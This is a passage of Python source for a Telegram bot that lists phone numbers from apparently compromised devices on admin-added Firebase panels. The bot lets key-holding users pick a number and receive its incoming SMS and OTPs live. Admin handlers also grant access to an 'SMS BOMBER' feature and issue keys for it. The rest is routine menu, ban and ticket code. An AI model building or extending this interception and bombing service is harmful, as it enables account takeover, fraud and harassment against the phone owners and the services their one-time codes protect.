                            "🔗 CHANNEL JOIN / REQUEST REQUIRED\n\n"
                            "Private channel → REQUEST TO JOIN\n"
                            "Public channel → JOIN\n\n"
                            f"Then tap {pe('cool')} CHECK MEMBERSHIP"
                        ),
                        reply_markup=kb,
                    )
                except Exception as exc2:
                    logger.error("start force-join last resort failed: %s", exc2)
            return

    # Main menu: captcha etc (Checker/File FREE — no OTP time required)
    if not await _require_access(update, context, require_otp=False):
        return

    stop_sms_monitor(uid)
    _stop_admin_panel_live_task(uid)
    sess = await _ensure_session(uid)
    sess["devices"] = {}
    sess["current_device"] = ""
    sess["mode"] = "online"
    sess["awaiting_fb_add"] = False
    context.user_data.pop("awaiting_url", None)
    context.user_data.pop("awaiting_fb_add", None)

    try:
        await _send_main_menu(context, update.effective_chat.id, first_name, uid)
    except Exception as exc:
        logger.exception("start_cmd _send_main_menu failed uid=%s: %s", uid, exc)
        try:
            await context.bot.send_message(
                chat_id=update.effective_chat.id,
                text="VIP ALL IN ONE BOT\n\nMenu load issue. Try /start again.",
                reply_markup=plain_main_kb(uid),
            )
        except Exception:
            pass


# ============================================================
# GENERATE NUMBER
# ============================================================
async def _safe_edit_callback_message(q, text: str, *, parse_mode=None, reply_markup=None, **kwargs):
    """Edit safely. Prefer premium emoji keyboards; never leave user with empty chat."""
    msg = q.message
    is_photo = bool(getattr(msg, "photo", None)) if msg else False
    text_kwargs = {k: v for k, v in kwargs.items() if k in (
        "disable_web_page_preview", "link_preview_options",
    )}
    too_long_for_caption = is_photo and len(text or "") > 900

    async def _try_edit(markup):
        if is_photo and not too_long_for_caption:
            await q.edit_message_caption(
                caption=text, parse_mode=parse_mode, reply_markup=markup)
            return True
        if not is_photo and msg:
            await q.edit_message_text(
                text, parse_mode=parse_mode, reply_markup=markup, **text_kwargs)
            return True
        return False

    async def _try_send(markup):
        chat_id = msg.chat_id if msg else (q.from_user.id if q.from_user else None)
        if not chat_id:
            return False
        await q.bot.send_message(
            chat_id=chat_id, text=text,
            parse_mode=parse_mode, reply_markup=markup, **text_kwargs)
        return True

    # 1) in-place edit with premium markup
    try:
        if await _try_edit(reply_markup):
            return True
    except Exception as e1:
        if "message is not modified" in str(e1).lower():
            return True
        logger.debug("safe edit primary: %s", e1)

    # 2) in-place edit with stripped markup (no custom emoji ids)
    plain_kb = _strip_custom_emoji_markup(reply_markup)
    if plain_kb is not reply_markup:
        try:
            if await _try_edit(plain_kb):
                return True
        except Exception as e1b:
            if "message is not modified" in str(e1b).lower():
                return True
            logger.debug("safe edit plain markup: %s", e1b)

    # 3) SEND new message first (premium), only then delete old
    sent = False
    try:
        sent = await _try_send(reply_markup)
    except Exception as e2:
        logger.debug("safe send premium kb: %s", e2)
        try:
            sent = await _try_send(plain_kb)
        except Exception as e3:
            logger.debug("safe send plain kb: %s", e3)
            try:
                sent = await _try_send(None)
            except Exception as e4:
                logger.error("safe send failed completely: %s", e4)
                try:
                    await q.answer("Error — /start dabao", show_alert=True)
                except Exception:
                    pass
                return False

    if sent and msg:
        try:
            await msg.delete()
        except Exception:
            pass
    return sent



async def generate_number_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show list of online numbers — user picks one → SMS monitor starts."""
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    if uid not in ADMIN_IDS and is_feature_down("generate"):
        await _safe_edit_callback_message(
            q, feature_down_text("generate"), parse_mode="HTML",
            reply_markup=main_home_kb(uid))
        return
    if uid not in ADMIN_IDS and is_feature_down("otp"):
        await _safe_edit_callback_message(
            q, feature_down_text("otp"), parse_mode="HTML",
            reply_markup=main_home_kb(uid))
        return
    sess = await _ensure_session(uid)
    if not global_fb_list:
        await _safe_edit_callback_message(
            q,
            f"{pe('warn')} <b>No Firebase panels</b>\nAdmin ne abhi FB add nahi kiya.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return
    await _safe_edit_callback_message(q, f"{pe('hourglass')} Loading numbers...")
    devices = dict(global_device_cache.get("devices") or {})
    if not devices:
        try:
            await refresh_global_device_cache()
            devices = dict(global_device_cache.get("devices") or {})
        except Exception as _rx:
            logger.warning("generate refresh cache: %s", _rx)
    sess["fb_list"] = list(global_fb_list)
    # only devices with a phone-like value
    numbered = []
    for did, info in devices.items():
        if not isinstance(info, dict):
            continue
        phone = str(info.get("phone") or "").strip()
        if not _is_real_phone(phone):
            # try raw device fields again
            phone = _get_mob_no(info.get("raw") or info)
        if _is_real_phone(phone):
            numbered.append((did, info, phone))
    if not numbered:
        await _safe_edit_callback_message(
            q,
            f"{pe('warn')} <b>Abhi koi online number ready nahi</b>\n\n"
            f"Background refresh chal raha hai — thodi der baad try karo.",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return
    # sort by phone
    numbered.sort(key=lambda x: x[2])
    # page from callback gen_page:N or default 0
    data = q.data or "generate_number"
    page = 0
    if data.startswith("gen_page:"):
        try:
            page = max(0, int(data.split(":")[1]))
        except ValueError:
            page = 0
    per_page = 8
    total_pages = max(1, (len(numbered) + per_page - 1) // per_page)
    page = min(page, total_pages - 1)
    chunk = numbered[page * per_page:(page + 1) * per_page]
    # stash full map in session for pick
    # index map avoids Telegram 64-byte callback_data limit
    sess["gen_pick_list"] = numbered  # [(did, info, phone), ...]
    lines = [
        f"{pe('online')} <b>CHOOSE NUMBER</b>",
        f"Total: <b>{len(numbered)}</b> · Page {page+1}/{total_pages}",
        "",
        "Number select karo → uspe OTP monitor start hoga.",
        "",
    ]
    rows = []
    base_i = page * per_page
    for j, (did, info, phone) in enumerate(chunk):
        idx_n = base_i + j
        tag = info.get("fb_tag") or "?"
        label = f"📞 {phone}"[:40]
        rows.append([InlineKeyboardButton(label, callback_data=f"gen_pick:{idx_n}")])
        lines.append(f"• <code>{html_escape(phone)}</code> · {html_escape(str(tag))}")
    nav = []
    if page > 0:
        nav.append(InlineKeyboardButton("◀️ PREV", callback_data=f"gen_page:{page-1}"))
    nav.append(InlineKeyboardButton(f"{page+1}/{total_pages}", callback_data="noop"))
    if page < total_pages - 1:
        nav.append(InlineKeyboardButton("NEXT ▶️", callback_data=f"gen_page:{page+1}"))
    if nav:
        rows.append(nav)
    rows.append([
        InlineKeyboardButton("🔄 REFRESH", callback_data="generate_number"),
        InlineKeyboardButton("🔍 NUMBER FINDER", callback_data="number_finder"),
    ])
    rows.append([InlineKeyboardButton("MAIN MENU", callback_data="main_home")])
    await _safe_edit_callback_message(
        q,
        "\n".join(lines),
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(rows),
    )


async def gen_pick_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """User selected a number — start SMS monitor on that device."""
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    data = q.data or ""
    sess = await _ensure_session(uid)
    device_id = ""
    info = None
    try:
        idx_n = int(data.split(":", 1)[1])
        lst = sess.get("gen_pick_list") or []
        if 0 <= idx_n < len(lst):
            device_id, info, _phone = lst[idx_n]
    except Exception:
        device_id = data.split(":", 1)[1] if ":" in data else ""
        info = (sess.get("gen_pick_map") or {}).get(device_id)
        if not info:
            info = (global_device_cache.get("devices") or {}).get(device_id)
    if not info or not device_id:
        await q.answer("Number expired — list refresh karo", show_alert=True)
        q.data = "generate_number"
        await generate_number_callback(update, context)
        return
    sess["devices"] = {device_id: info}
    sess["current_device"] = device_id
    sess["mode"] = "online"
    sess["fb_list"] = list(global_fb_list)
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or real_cid
    chat_id = q.message.chat_id
    stop_sms_monitor(uid)
    # delete old monitor msgs
    current_state = sms_monitor_state.get(uid)
    if current_state:
        for msg_id in current_state.get("sent_message_ids", []) or []:
            try:
                await context.bot.delete_message(chat_id=chat_id, message_id=msg_id)
            except Exception:
                pass
    baseline_fingerprints = set()
    try:
        baseline_pairs = await fetch_last_sms(info.get("fb_url", ""), real_cid, limit=50)
        baseline_fingerprints = {
            _msg_fingerprint(key, message) for key, message in baseline_pairs
        }
    except Exception as exc:
        logger.warning("SMS baseline: %s", exc)
    start_sms_monitor(
        context.bot, uid, chat_id, device_id, unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""),
    )
    text_msg = (
        f"{pe('check')} <b>NUMBER SELECTED</b>\n\n"
        f"{pe('online')} Phone: <code>{html_escape(str(phone))}</code>\n"
        f"{pe('eyes')} Device: <code>{html_escape(str(real_cid))}</code>\n"
        f"{pe('diamond')} Panel: <code>{html_escape(str(tag))}</code>\n\n"
        f"{pe('bell')} <b>OTP Monitor ON</b>\n"
        f"Is number pe naya SMS/OTP yahan aayega."
    )
    await _safe_edit_callback_message(
        q, text_msg, parse_mode="HTML",
        reply_markup=device_actions_kb(device_id, "online"),
    )


async def number_finder_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Scan all FBs live for devices that have numbers, list them, pick → monitor."""
    q = update.callback_query
    await q.answer()
    if not await _require_access(update, context, edit_target=q.message):
        return
    uid = q.from_user.id
    if uid not in ADMIN_IDS and is_feature_down("otp"):
        await _safe_edit_callback_message(
            q, feature_down_text("otp"), parse_mode="HTML",
            reply_markup=main_home_kb(uid))
        return
    if not global_fb_list:
        await _safe_edit_callback_message(
            q, f"{pe('warn')} No Firebase panels.", parse_mode="HTML",
            reply_markup=connect_inline_kb())
        return
    await _safe_edit_callback_message(
        q, f"{pe('search')} <b>NUMBER FINDER</b>\n\nSaari panels scan ho rahi hain...",
        parse_mode="HTML",
    )
    try:
        devices = await fetch_devices_all_firebases(list(global_fb_list), only_online=True)
    except Exception as exc:
        logger.warning("number_finder scan: %s", exc)
        devices = dict(global_device_cache.get("devices") or {})
    if not isinstance(devices, dict):
        devices = {}
    numbered = []
    for did, info in devices.items():
        if not isinstance(info, dict):
            continue
        phone = str(info.get("phone") or "").strip()
        if not _is_real_phone(phone):
            phone = _get_mob_no(info.get("raw") or info)
        if _is_real_phone(phone):
            numbered.append((did, info, phone))
    numbered.sort(key=lambda x: x[2])
    sess = await _ensure_session(uid)
    sess["fb_list"] = list(global_fb_list)
    sess["gen_pick_map"] = {did: info for did, info, _ in numbered}
    sess["devices"] = {did: info for did, info, _ in numbered}
    if not numbered:
        await _safe_edit_callback_message(
            q,
            f"{pe('warn')} <b>NUMBER FINDER</b>\n\n"
            f"Scan complete — koi number wala online device nahi mila.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 SCAN AGAIN", callback_data="number_finder")],
                [InlineKeyboardButton("GENERATE LIST", callback_data="generate_number")],
                [InlineKeyboardButton("MAIN MENU", callback_data="main_home")],
            ]),
        )
        return
    lines = [
        f"{pe('search')} <b>NUMBER FINDER</b>",
        f"Found <b>{len(numbered)}</b> numbers (online)",
        "",
        "Select number → OTP monitor start:",
        "",
    ]
    rows = []
    for did, info, phone in numbered[:25]:
        tag = info.get("fb_tag") or "?"
        lines.append(f"• <code>{html_escape(phone)}</code> · {html_escape(str(tag))}")
        rows.append([
            InlineKeyboardButton(
                f"📞 {phone}"[:40],
                callback_data=f"gen_pick:{did[:40]}",
            )
        ])
    if len(numbered) > 25:
        lines.append(f"… +{len(numbered)-25} more (list trimmed)")
    rows.append([InlineKeyboardButton("🔄 SCAN AGAIN", callback_data="number_finder")])
    rows.append([InlineKeyboardButton("MAIN MENU", callback_data="main_home")])
    await _safe_edit_callback_message(
        q, "\n".join(lines), parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(rows),
    )



# ============================================================
# REDEEM + GENKEY COMMANDS
# ============================================================
async def redeem_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """User: /redeem VIP-XXXX-XXXX-XXXX"""
    user = update.effective_user
    user_id = user.id if user else 0
    args = context.args or []
    if not args:
        await update.message.reply_text(
            "🔑 <b>Redeem Key</b>\n\n"
            "Usage: <code>/redeem VIP-XXXX-XXXX-XXXX</code>\n\n"
            "OTP Dashboard unlock ke liye key chahiye.\n"
            f"Ya refer karo (1 refer = {REFERRAL_HOURS}h).\n\n"
            "🟢 Checker section FREE hai — key nahi chahiye.",
            parse_mode="HTML",
            reply_markup=main_home_kb(user_id),
        )
        return
    code = args[0].strip().upper()
    result = await redeem_key(user_id, code)
    if result.get("success"):
        await update.message.reply_text(
            f"✅ <b>Key Redeemed!</b>\n\n"
            f"🔑 <code>{code}</code>\n"
            f"⏳ Granted: <b>{result['hours']:g} hours</b>\n"
            f"📊 Your access: <b>{result['access_time']}</b>\n"
            f"👥 Key slots left: <code>{result['remaining_slots']}/{result['max_uses']}</code>\n\n"
            "Ab OTP Dashboard use kar sakte ho 👇",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("OTP DASHBOARD", callback_data="mode_otp")],
                [InlineKeyboardButton("CHECKER 🆓", callback_data="mode_checker")],
                [InlineKeyboardButton("MAIN MENU", callback_data="main_home")],
            ]),
        )
        return
    reason = result.get("reason")
    if reason == "invalid":
        msg = "❌ Invalid key. Check and try again."
    elif reason == "disabled":
        msg = "❌ This key is disabled / exhausted."
    elif reason == "already_used":
        msg = "⚠️ You already redeemed this key."
    elif reason == "limit_reached":
        msg = f"❌ Key limit reached (max {result.get('max_uses', '?')} users)."
    else:
        msg = "❌ Redeem failed."
    await update.message.reply_text(
        f"{msg}\n\n🟢 Checker section still FREE.",
        parse_mode="HTML",
        reply_markup=main_home_kb(user_id),
    )


async def genkey_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin: /genkey <hours> [max_users]"""
    user = update.effective_user
    user_id = user.id if user else 0
    if user_id not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    args = context.args or []
    if not args:
        await update.message.reply_text(
            "🔑 <b>Generate Key</b>\n\n"
            "Usage: <code>/genkey hours [max_users]</code>\n\n"
            "Examples:\n"
            "<code>/genkey 24</code> — 24h, 1 user\n"
            "<code>/genkey 12 10</code> — 12h, 10 users can redeem\n"
            "<code>/genkey 48 5</code> — 48h, max 5 redeems",
            parse_mode="HTML",
        )
        return
    try:
        hours = float(args[0])
        max_uses = int(args[1]) if len(args) > 1 else 1
    except (ValueError, TypeError):
        await update.message.reply_text("❌ Invalid numbers. Example: <code>/genkey 24 5</code>", parse_mode="HTML")
        return
    if hours <= 0 or max_uses < 1:
        await update.message.reply_text("❌ hours > 0 and max_users >= 1 required.")
        return
    code = create_redeem_key(hours, max_uses, user_id)
    await update.message.reply_text(
        f"✅ <b>Key Created</b>\n\n"
        f"🔑 <code>{code}</code>\n"
        f"⏳ Hours: <b>{hours:g}</b>\n"
        f"👥 Max users: <b>{max_uses}</b>\n\n"
        f"Share: <code>/redeem {code}</code>",
        parse_mode="HTML",
    )


# ============================================================
# ADMIN COMMAND
# ============================================================
async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text(
        "🛠 *Admin Panel*\n\nSelect an action:",
        parse_mode="Markdown", reply_markup=admin_panel_kb(uid))


# ============================================================
# CAPTCHA INPUT
# ============================================================
async def captcha_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if "force_join_captcha" not in context.user_data:
        return
    raw = (update.message.text or "").strip()
    try:
        answer = int(re.sub(r"\D", "", raw))
    except ValueError:
        await update.message.reply_text(
            _bold_blockquote("❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Sirf number bhejein."),
            parse_mode="HTML")
        return
    if answer != context.user_data.get("force_join_captcha"):
        question, new_answer = _new_math_captcha()
        context.user_data["force_join_captcha"] = new_answer
        await update.message.reply_text(
            _bold_blockquote(f"❌ 𝗪𝗥𝗢𝗡𝗚 𝗔𝗡𝗦𝗪𝗘𝗥\n\n🧮 Try: {question} = ?"),
            parse_mode="HTML")
        return
    context.user_data.pop("force_join_captcha", None)
    context.user_data["force_join_verified"] = True
    verified_access_users.add(update.effective_user.id)

    await update.message.reply_text(
        _bold_blockquote("✅ 𝗖𝗔𝗣𝗧𝗖𝗛𝗔 𝗩𝗘𝗥𝗜𝗙𝗜𝗘𝗗\n\n✅ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗥𝗔𝗡𝗧𝗘𝗗!"),
        parse_mode="HTML")

    await _send_main_menu(context, update.effective_chat.id,
                          update.effective_user.first_name or "User",
                          update.effective_user.id)


# ============================================================
# ADMIN TEXT INPUT
# ============================================================
async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")

    # ---------- TICKET REPLY ----------
    if isinstance(action, str) and action.startswith("ticket_reply:"):
        try:
            tid = int(action.split(":", 1)[1])
        except ValueError:
            context.user_data.pop("admin_action", None)
            await update.message.reply_text("Invalid ticket.")
            return
        t = get_ticket(tid)
        if not t:
            context.user_data.pop("admin_action", None)
            await update.message.reply_text("Ticket not found.")
            return
        reply_text = (update.message.text or "").strip()
        if not reply_text:
            await update.message.reply_text("Empty reply.")
            return
        add_ticket_reply(tid, by=f"admin:{uid}", text=reply_text)
        context.user_data.pop("admin_action", None)
        try:
            await context.bot.send_message(
                chat_id=int(t.get("user_id")),
                text=(
                    f"🎫 <b>Admin reply on Ticket #{tid}</b>\n\n"
                    f"{html_escape(reply_text)}"
                ),
                parse_mode="HTML",
            )
        except Exception as exc:
            logger.info("ticket reply to user failed: %s", exc)
        await update.message.reply_text(
            f"✅ Reply sent for ticket #{tid}.",
            reply_markup=admin_panel_kb(uid))
        return

    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    # ---------- ADD ADMIN (owner only): expects "<user_id>" ----------
    if action == "add_admin":
        if not is_owner(uid):
            context.user_data.pop("admin_action", None)
            await update.message.reply_text(
                "⛔ Sirf owner admin add kar sakta hai.",
                reply_markup=admin_panel_kb(uid))
            return
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid numeric user ID bhejein.\nExample: `123456789`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
            return
        result = add_admin_user(target_uid)
        context.user_data.pop("admin_action", None)
        if result["success"]:
            notified = False
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "👑 𝗔𝗗𝗠𝗜𝗡 𝗚𝗥𝗔𝗡𝗧𝗘𝗗\n\n"
                        "✅ Ab aap admin panel use kar sakte ho.\n"
                        "Send /admin"),
                    parse_mode="HTML")
                notified = True
            except Exception as exc:
                logger.info("add-admin notify failed for %s: %s", target_uid, exc)
            await update.message.reply_text(
                f"✅ *Admin Added*\n\n"
                f"👤 User: `{target_uid}`\n"
                f"📨 Notified: `{'Yes' if notified else 'No'}`\n"
                f"👑 Total admins: `{len(ADMIN_IDS)}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
        else:
            reason = result.get("reason")
            msg = {
                "owner": "❌ Owner already super-admin hai.",
                "already": "⚠️ Yeh user pehle se admin hai.",
            }.get(reason, "❌ Failed.")
            await update.message.reply_text(msg, reply_markup=admin_panel_kb(uid))
        return

    # ---------- REMOVE ADMIN (owner only): expects "<user_id>" ----------
    if action == "remove_admin":
        if not is_owner(uid):
            context.user_data.pop("admin_action", None)
            await update.message.reply_text(
                "⛔ Sirf owner admin remove kar sakta hai.",
                reply_markup=admin_panel_kb(uid))
            return
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid numeric user ID bhejein.\nExample: `123456789`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
            return
        result = remove_admin_user(target_uid)
        context.user_data.pop("admin_action", None)
        if result["success"]:
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "⚠️ 𝗔𝗗𝗠𝗜𝗡 𝗥𝗘𝗠𝗢𝗩𝗘𝗗\n\n"
                        "Aapka admin access hata diya gaya hai."),
                    parse_mode="HTML")
            except Exception as exc:
                logger.info("remove-admin notify failed for %s: %s", target_uid, exc)
            await update.message.reply_text(
                f"✅ *Admin Removed*\n\n"
                f"👤 User: `{target_uid}`\n"
                f"👑 Remaining admins: `{len(ADMIN_IDS)}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
        else:
            reason = result.get("reason")
            msg = {
                "owner": "❌ Owner ko remove nahi kar sakte.",
                "not_admin": "⚠️ Yeh user admin nahi hai.",
            }.get(reason, "❌ Failed.")
            await update.message.reply_text(msg, reply_markup=admin_panel_kb(uid))
        return

    # ---------- BAN USER: expects "<user_id>" ----------
    if action == "ban_user":
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid numeric user ID bhejein.\nExample: `123456789`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
            return
        if target_uid == OWNER_ID:
            await update.message.reply_text(
                "❌ Owner ko ban nahi kar sakte.",
                reply_markup=admin_panel_kb(uid))
            return
        if target_uid in ADMIN_IDS and not is_owner(uid):
            await update.message.reply_text(
                "⛔ Dusre admin ko sirf owner ban kar sakta hai.",
                reply_markup=admin_panel_kb(uid))
            return
        if target_uid == uid:
            await update.message.reply_text(
                "❌ Khud ko ban nahi kar sakte.",
                reply_markup=admin_panel_kb(uid))
            return
        result = ban_user(target_uid)
        context.user_data.pop("admin_action", None)
        if result["success"]:
            stop_sms_monitor(target_uid)
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "🚫 𝗬𝗢𝗨 𝗔𝗥𝗘 𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                        "⛔ Bot access band kar diya gaya hai."),
                    parse_mode="HTML")
            except Exception as exc:
                logger.info("ban notify failed for %s: %s", target_uid, exc)
            await update.message.reply_text(
                f"🚫 *User Banned*\n\n"
                f"👤 User: `{target_uid}`\n"
                f"📋 Total banned: `{len(BANNED_USERS)}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
        else:
            reason = result.get("reason")
            msg = {
                "owner": "❌ Owner ko ban nahi kar sakte.",
                "already": "⚠️ Yeh user pehle se banned hai.",
            }.get(reason, "❌ Failed.")
            await update.message.reply_text(msg, reply_markup=admin_panel_kb(uid))
        return

    # ---------- UNBAN USER: expects "<user_id>" ----------
    if action == "unban_user":
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid numeric user ID bhejein.\nExample: `123456789`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
            return
        result = unban_user(target_uid)
        context.user_data.pop("admin_action", None)
        if result["success"]:
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=_bold_blockquote(
                        "✅ 𝗨𝗡𝗕𝗔𝗡𝗡𝗘𝗗\n\n"
                        "Aapka bot access wapas mil gaya hai.\n"
                        "Send /start"),
                    parse_mode="HTML")
            except Exception as exc:
                logger.info("unban notify failed for %s: %s", target_uid, exc)
            await update.message.reply_text(
                f"✅ *User Unbanned*\n\n"
                f"👤 User: `{target_uid}`\n"
                f"📋 Remaining banned: `{len(BANNED_USERS)}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid))
        else:
            await update.message.reply_text(
                "⚠️ Yeh user banned list mein nahi hai.",
                reply_markup=admin_panel_kb(uid))
        return


    if action == "host_approve":
        # legacy: redirect message
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            "Per-file approval use karo: BOT HOSTING → PENDING APPROVALS",
            reply_markup=admin_panel_kb(uid),
        )
        return

    if action == "host_revoke":
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text("❌ Valid user ID.", reply_markup=admin_panel_kb(uid))
            return
        host_ban(target_uid)
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ Hosting banned for `{target_uid}`",
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(uid),
        )
        return
        result = revoke_hosting(target_uid)
        context.user_data.pop("admin_action", None)
        if result.get("success"):
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text="🚫 Aapka <b>BOT HOSTING</b> access revoke ho gaya.",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await update.message.reply_text(
                f"✅ Hosting revoked for `{target_uid}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
        else:
            await update.message.reply_text(
                "⚠️ User approved list mein nahi tha.",
                reply_markup=admin_panel_kb(uid),
            )
        return

    # ---------- GENKEY: expects "<hours> [max_uses]" ----------

    if action == "bomber_approve":
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid user ID bhejein.",
                reply_markup=admin_panel_kb(uid))
            return
        result = approve_bomber(target_uid)
        context.user_data.pop("admin_action", None)
        if result.get("success"):
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=(
                        f"{pe('rocket')} <b>SMS Bomber Approved!</b>\n\n"
                        f"Ab aap <b>SMS BOMBER</b> use kar sakte ho.\n"
                        f"Main menu → SMS BOMBER"
                    ),
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await update.message.reply_text(
                f"✅ Bomber approved for `{target_uid}`\n"
                f"Total approved: `{len(BOMBER_APPROVED)}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
        else:
            await update.message.reply_text(
                "⚠️ Already approved.",
                reply_markup=admin_panel_kb(uid),
            )
        return

    if action == "bomber_revoke":
        try:
            target_uid = int(text.strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Valid user ID bhejein.",
                reply_markup=admin_panel_kb(uid))
            return
        result = revoke_bomber(target_uid)
        context.user_data.pop("admin_action", None)
        if result.get("success"):
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=f"{pe('cross')} Aapka <b>SMS BOMBER</b> access revoke ho gaya.",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await update.message.reply_text(
                f"✅ Bomber revoked for `{target_uid}`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
        else:
            await update.message.reply_text(
                "⚠️ User approved list mein nahi tha.",
                reply_markup=admin_panel_kb(uid),
            )
        return


    if action == "bomber_genkey":
        parts = (text or "").strip().split(None, 1)
        try:
            max_uses = int(parts[0]) if parts else 1
            if max_uses < 1:
                max_uses = 1
            if max_uses > 1000:
                max_uses = 1000
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Number bhejo. Example: `5` ya `1 promo`",
                parse_mode="Markdown",
                reply_markup=admin_back_kb(),
            )
            return
        note = parts[1] if len(parts) > 1 else ""
        code = create_bomber_key(max_uses=max_uses, created_by=uid, note=note)
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"{pe('key')} <b>Bomber Key Created</b>\n\n"
            f"🔑 <code>{code}</code>\n"
            f"👥 Max uses: <b>{max_uses}</b>\n"
            f"📝 Note: <code>{html_escape(note) if note else '—'}</code>\n\n"
            f"Users: SMS BOMBER → Redeem Bomber Key",
            parse_mode="HTML",
            reply_markup=admin_panel_kb(uid),
        )
        return


    if action == "genkey":
        parts = text.split()
        try:
            hours = float(parts[0])
            max_uses = int(parts[1]) if len(parts) > 1 else 1
        except (ValueError, IndexError, TypeError):
            await update.message.reply_text(
                "❌ Format: `<hours> <max_users>`\nExample: `24 5`",
                parse_mode="Markdown",
                reply_markup=admin_panel_kb(uid),
            )
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 0 se {GIFT_ACCESS_MAX_HOURS} ke beech.",
                reply_markup=admin_panel_kb(uid),
            )
            return
        if max_uses < 1 or max_uses > 10000:
            await update.message.reply_text(
                "❌ Max users 1–10000.",
                reply_markup=admin_panel_kb(uid),
            )
            return
        code = create_redeem_key(hours, max_uses, uid)
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ *Key Generated*\n\n"
            f"🔑 Key: `{code}`\n"
            f"⏳ Hours: `{hours:g}`\n"
            f"👥 Max users: `{max_uses}`\n\n"
            f"Users redeem with:\n`/redeem {code}`",
            parse_mode="Markdown",
            reply_markup=admin_panel_kb(uid),
        )
        return

    # ---------- GIFT SINGLE: expects "<user_id> <hours>" ----------
    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text(
                "❌ Format: `<user_id> <hours>`\n"
                "Example: `123456789 5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        try:
            target_uid = int(parts[0].strip())
            hours = float(parts[1].strip())
        except (ValueError, TypeError):
            await update.message.reply_text(
                "❌ Invalid user ID or hours. Example: `123456789 5`",
                parse_mode="Markdown", reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text(
                f"❌ Hours 1 se {GIFT_ACCESS_MAX_HOURS} ke beech hone chahiye.",
                reply_markup=admin_gift_kb())
            return
        seconds = int(hours * 3600)
        _ensure_user_record(target_uid)
        grant_access(target_uid, seconds)
        context.user_data.pop("admin_action", None)
        remaining = format_remaining_time(target_uid)
        # Notify user
        notified = False
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
